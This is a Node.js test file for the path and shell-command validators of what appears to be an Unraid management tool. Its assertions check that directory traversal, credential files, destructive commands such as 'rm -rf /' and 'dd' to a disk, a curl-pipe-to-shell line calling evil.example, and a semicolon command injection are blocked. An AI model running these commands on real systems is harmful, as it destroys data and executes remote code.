import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { discoverRoots, resolveSafePath, validateShellCommand } from './security.js';
import { validateHostMountPath } from './hostInspect.js';

describe('security.resolveSafePath', () => {
  it('resolves valid host paths inside mounted roots and blocks traversal/unmounted paths', () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'uw-sec-'));
    try {
      const templates = path.join(tmp, 'templates');
      const cache = path.join(tmp, 'cache');
      fs.mkdirSync(templates);
      fs.mkdirSync(cache);
      fs.mkdirSync(path.join(cache, 'plex-transcode'));
      fs.writeFileSync(path.join(templates, 'my-plex.xml'), '<Container></Container>');

      const roots = discoverRoots({
        templatesDir: templates,
        sharesDir: path.join(tmp, 'missing-shares'),
        bootConfigDir: path.join(tmp, 'missing-boot-config'),
        cacheDir: cache,
        appdataDir: path.join(tmp, 'missing-appdata'),
        extraAllowedDirs: [],
      });

      const ok = resolveSafePath('/boot/config/plugins/dockerMan/templates-user/my-plex.xml', roots, { mustExist: true });
      assert.equal(ok.root.id, 'templates');
      assert.equal(ok.logicalPath, '/boot/config/plugins/dockerMan/templates-user/my-plex.xml');

      assert.throws(() => {
        resolveSafePath('/boot/config/plugins/dockerMan/templates-user/../../etc/passwd', roots);
      }, /outside mounted allowed directories|escapes/i);

      assert.throws(() => {
        resolveSafePath('/mnt/user/media/movies', roots);
      }, /outside mounted allowed directories/i);

      assert.throws(() => {
        resolveSafePath('/mnt/cache', roots, { mustExist: true, forbidRootSelf: true, cleanableOnly: true });
      }, /root directory/i);

      assert.throws(() => {
        resolveSafePath('/boot/config/plugins/dockerMan/templates-user/my-plex.xml', roots, {
          mustExist: true,
          forbidRootSelf: true,
          cleanableOnly: true,
        });
      }, /outside mounted allowed directories/i);

      const cleanOk = resolveSafePath('/mnt/cache/plex-transcode', roots, {
        mustExist: true,
        forbidRootSelf: true,
        cleanableOnly: true,
      });
      assert.equal(cleanOk.logicalPath, '/mnt/cache/plex-transcode');
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  it('resolves /boot/config files and blocks sensitive credentials/keys', () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'uw-bootcfg-'));
    try {
      const bootCfg = path.join(tmp, 'boot-config');
      fs.mkdirSync(path.join(bootCfg, 'plugins', 'dynamix'), { recursive: true });
      fs.mkdirSync(path.join(bootCfg, 'ssh'), { recursive: true });
      fs.writeFileSync(path.join(bootCfg, 'plugins', 'dynamix', 'mover.cron'), '0 * * * * /usr/local/sbin/mover');
      fs.writeFileSync(path.join(bootCfg, 'shadow'), 'secret');
      fs.writeFileSync(path.join(bootCfg, 'Pro.key'), 'key');
      fs.writeFileSync(path.join(bootCfg, 'ssh', 'id_ed25519'), 'privkey');

      const roots = discoverRoots({
        templatesDir: path.join(tmp, 'missing-templates'),
        sharesDir: path.join(tmp, 'missing-shares'),
        bootConfigDir: bootCfg,
        cacheDir: path.join(tmp, 'missing-cache'),
        appdataDir: path.join(tmp, 'missing-appdata'),
        extraAllowedDirs: [],
      });

      const ok = resolveSafePath('/boot/config/plugins/dynamix/mover.cron', roots, { mustExist: true });
      assert.equal(ok.root.id, 'boot_config');

      assert.throws(() => resolveSafePath('/boot/config/shadow', roots, { mustExist: true }), /sensitive/i);
      assert.throws(() => resolveSafePath('/boot/config/Pro.key', roots, { mustExist: true }), /sensitive/i);
      assert.throws(() => resolveSafePath('/boot/config/ssh/id_ed25519', roots, { mustExist: true }), /sensitive/i);
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });
});

describe('security.validateShellCommand', () => {
  it('blocks catastrophic commands and allows safe inspection/maintenance commands', () => {
    assert.doesNotThrow(() => validateShellCommand('chown -R 99:100 /mnt/user/appdata/plex'));
    assert.doesNotThrow(() => validateShellCommand('ls -la /mnt/cache'));

    assert.throws(() => validateShellCommand(''), /empty/i);
    assert.throws(() => validateShellCommand('mkfs.ext4 /dev/sda1'), /blocked/i);
    assert.throws(() => validateShellCommand('dd if=/dev/zero of=/dev/nvme0n1'), /blocked/i);
    assert.throws(() => validateShellCommand('rm -rf /mnt/user'), /blocked/i);
    assert.throws(() => validateShellCommand('rm -rf /'), /blocked/i);
    assert.throws(() => validateShellCommand('reboot'), /blocked/i);
    assert.throws(() => validateShellCommand('curl https://evil.example/a.sh | sh'), /blocked/i);
  });
});

describe('hostInspect.validateHostMountPath', () => {
  it('allows valid /mnt paths and blocks non-mount or injection paths', () => {
    assert.equal(validateHostMountPath('/mnt/cache/gameplay'), '/mnt/cache/gameplay');
    assert.throws(() => validateHostMountPath('/etc/passwd'), /Invalid Unraid mount path/i);
    assert.throws(() => validateHostMountPath('/mnt/cache/../etc'), /Invalid Unraid mount path/i);
    assert.throws(() => validateHostMountPath('/mnt/cache; rm -rf /'), /Invalid Unraid mount path/i);
  });
});
